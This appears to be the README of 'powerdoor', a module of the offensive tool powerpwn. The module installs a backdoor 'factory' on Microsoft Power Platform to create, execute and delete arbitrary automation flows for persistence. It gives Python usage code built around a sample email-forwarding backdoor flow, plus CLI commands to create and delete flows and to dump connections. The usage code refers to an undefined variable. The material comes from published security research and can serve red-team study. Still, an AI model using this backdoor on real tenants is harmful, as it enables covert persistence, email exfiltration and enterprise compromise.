# Description

Maintain persistency on Power Platform by installing an automation factory that creates, executes and deletes arbitrary commands.

This capability was first presented at a DEFCON30 talk titled [Low Code High Risk - Enterprise Domination via Low Code Abuse](https://forum.defcon.org/node/242003):

[![DEF CON 30 - Michael Bargury - Low Code High Risk - Enterprise Domination via Low Code Abuse](https://img.youtube.com/vi/D3A62Rzozq4/0.jpg)](https://www.youtube.com/watch?v=D3A62Rzozq4&t=1474s)

Inspired by a 2020 APT-related incident reported by Microsoft DART:
> Threat actors create rules in the company's IT environment to automate data exfiltration to a third-party cloud storage solution.

For more info about the incident:
* ([Microsoft DART report](https://www.microsoft.com/en-us/security/blog/wp-content/uploads/2020/03/then-there-were-six.pdf) 
* [Analysis focused on Power Automate](https://www.zenity.io/hackers-abuse-low-code-platforms-and-turn-them-against-their-owners/)

# Usage

```python
from powerpwn.powerdoor.backdoor_flow import BackdoorFlow
from powerpwn.powerdoor.samples.forward_email_backdoor_flow import SAMPLE_FLOW
POST_URL = ""
factory = BackdoorFlow(post_url=POST_URL)

flow = factory.create_flow(
    environment_id=SAMPLE_FLOW["environment"], 
    flow_display_name=SAMPLE_FLOW["flowDisplayName"], 
    flow_definition=SAMPLE_FLOW["flowDefinition"], 
    flow_state=SAMPLE_FLOW["flowState"], 
    connection_references=EXAMPLE["connectionReferences"]
)

factory.delete_flow(environment_id=SAMPLE_FLOW["environment"], flow_id=flow["name"])
```

**From powerpwn cli**
* Run `powerpwn --help` to get all available commands.
* To create flow run `powerpwn create-flow -e {environment-id} -webhook-url {url to installed factory} -i {full path to input}`
	* You can find an example to input file in samples/sample_backdoor_flow_cli_input.json
* To delete flow run `powerpwn delete-flow -e {environment-id} -webhook-url {url to installed factory} -f {flow-id}`
* To get all connections run `powerpwn get-connections -e {environment-id} -webhook-url {url to installed factory} -o {output file}`
